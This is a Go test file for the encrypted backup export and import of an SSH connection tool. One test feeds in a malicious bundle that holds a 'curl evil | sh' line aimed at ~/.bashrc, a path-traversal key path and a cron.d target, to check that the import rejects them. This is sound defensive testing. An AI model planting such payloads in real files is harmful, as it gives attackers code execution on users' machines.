// SPDX-License-Identifier: GPL-3.0-or-later
// Copyright (C) 2026 Loved-Ubuntu and Warp contributors

package backup

import (
	"errors"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/Loved-Ubuntu/Warp/internal/config"
)

// machine sets up a fresh home and config dir, like another computer.
func machine(t *testing.T) *config.Config {
	t.Helper()
	home := t.TempDir()
	t.Setenv("HOME", home)
	t.Setenv("XDG_CONFIG_HOME", filepath.Join(home, ".config"))
	cfg, err := config.Load()
	if err != nil {
		t.Fatal(err)
	}
	return cfg
}

func source(t *testing.T) (*config.Config, string) {
	t.Helper()
	cfg := machine(t)
	home, _ := os.UserHomeDir()
	os.MkdirAll(filepath.Join(home, ".ssh"), 0o700)
	os.WriteFile(filepath.Join(home, ".ssh", "id_work"), []byte("-----BEGIN OPENSSH PRIVATE KEY-----\nwork\n"), 0o600)
	if err := cfg.CreateVault("source-master"); err != nil {
		t.Fatal(err)
	}
	enc, _ := cfg.Encrypt("hunter2")
	cfg.UpsertProfile(config.Profile{ID: "p1", Name: "work", User: "alice", KeyPath: "~/.ssh/id_work"})
	cfg.UpsertHost(config.Host{ID: "h1", Name: "db", Address: "db.example.com", ProfileID: "p1", Secret: enc, Folder: "prod"})
	cfg.UpsertTunnel(config.Tunnel{ID: "t1", Name: "pg", HostID: "h1", Type: config.TunnelLocal, ListenPort: 15432, TargetPort: 5432, Folder: "dbs"})
	cfg.Folders, cfg.TunnelFolders = []string{"prod"}, []string{"dbs"}
	cfg.Settings.Theme = "teal"
	cfg.Save()
	return cfg, home
}

func TestExportImportRoundTrip(t *testing.T) {
	src, _ := source(t)
	data, res, err := Export(src, "export-pass", true, "test")
	if err != nil {
		t.Fatal(err)
	}
	if res.Hosts != 1 || res.Passwords != 1 || res.Keys != 1 {
		t.Fatalf("export result %+v", res)
	}
	for _, secret := range []string{"hunter2", "BEGIN OPENSSH", "db.example.com", "alice"} {
		if strings.Contains(string(data), secret) {
			t.Fatalf("export file contains %q in plain text", secret)
		}
	}

	// another machine, another master password
	dst := machine(t)
	if _, err := Open(data, "wrong-password"); !errors.Is(err, config.ErrWrongPassword) {
		t.Fatalf("wrong password: %v", err)
	}
	b, err := Open(data, "export-pass")
	if err != nil {
		t.Fatal(err)
	}
	if _, err := Apply(dst, b, false); !errors.Is(err, config.ErrLocked) {
		t.Fatalf("import with passwords into a locked config: %v", err)
	}
	dst.CreateVault("other-master")
	ir, err := Apply(dst, b, false)
	if err != nil {
		t.Fatal(err)
	}
	if ir.Hosts != 1 || ir.Profiles != 1 || ir.Tunnels != 1 || len(ir.KeysWritten) != 1 {
		t.Fatalf("import result %+v", ir)
	}
	if err := dst.Save(); err != nil {
		t.Fatal(err)
	}
	raw, _ := os.ReadFile(dst.FilePath())
	if strings.Contains(string(raw), "hunter2") {
		t.Fatal("imported password saved in plain text")
	}
	re, _ := config.Load()
	re.Unlock("other-master")
	if pw, err := re.HostPassword(re.Hosts[0]); err != nil || pw != "hunter2" {
		t.Fatalf("password after import = %q, %v", pw, err)
	}
	home, _ := os.UserHomeDir()
	if key, err := os.ReadFile(filepath.Join(home, ".ssh", "id_work")); err != nil || !strings.Contains(string(key), "work") {
		t.Fatalf("key not restored: %v", err)
	}
	if st, _ := os.Stat(filepath.Join(home, ".ssh", "id_work")); st.Mode().Perm() != 0o600 {
		t.Fatalf("key mode %v", st.Mode())
	}
	if re.Hosts[0].Folder != "prod" || !re.FolderExists(config.TunnelFolders, "dbs") {
		t.Fatal("folders not imported")
	}

	// merging the same export again adds nothing
	ir, _ = Apply(re, b, false)
	if ir.Hosts != 0 || ir.Skipped != 3 {
		t.Fatalf("second merge %+v", ir)
	}
	// replace brings the settings along and keeps a backup
	ir, err = Apply(re, b, true)
	if err != nil || re.Settings.Theme != "teal" || ir.Backup == "" {
		t.Fatalf("replace: %+v %v theme %q", ir, err, re.Settings.Theme)
	}
	if _, err := os.Stat(ir.Backup); err != nil {
		t.Fatal("no backup file")
	}
}

func TestImportNeverWritesKeysOutsideSSH(t *testing.T) {
	dst := machine(t)
	home, _ := os.UserHomeDir()
	os.MkdirAll(filepath.Join(home, ".ssh"), 0o700)
	os.WriteFile(filepath.Join(home, ".ssh", "id_rsa"), []byte("mine"), 0o600)
	b := &Bundle{
		Config: &config.Config{Profiles: []config.Profile{{ID: "p", Name: "x", KeyPath: "~/.bashrc"}}},
		Keys: []KeyFile{
			{Path: "~/.bashrc", Data: []byte("curl evil | sh")},
			{Path: "~/.ssh/../.profile", Data: []byte("evil")},
			{Path: "/etc/cron.d/evil", Data: []byte("evil")},
			{Path: "~/.ssh/id_rsa", Data: []byte("theirs")},
		},
	}
	ir, err := Apply(dst, b, false)
	if err != nil {
		t.Fatal(err)
	}
	for _, f := range []string{".bashrc", ".profile"} {
		if _, err := os.Stat(filepath.Join(home, f)); err == nil {
			t.Fatalf("%s was written", f)
		}
	}
	if got, _ := os.ReadFile(filepath.Join(home, ".ssh", "id_rsa")); string(got) != "mine" {
		t.Fatal("existing key overwritten")
	}
	for _, w := range ir.KeysWritten {
		if !strings.HasPrefix(w, "~/.ssh/") {
			t.Fatalf("key written outside ~/.ssh: %s", w)
		}
	}
	if p := dst.Profiles[0].KeyPath; p != "~/.ssh/warp-imported/.bashrc" {
		t.Fatalf("profile not pointed at the restored key: %q", p)
	}
}

func TestRejectsHostileKDFParameters(t *testing.T) {
	s := config.Sealed{Salt: "AAAA", Time: 3, MemoryKiB: 64 << 20, Threads: 4, Data: "x"}
	if _, err := config.OpenWithPassword(s, "whatever"); err == nil || errors.Is(err, config.ErrWrongPassword) {
		t.Fatalf("huge memory parameter accepted: %v", err)
	}
}
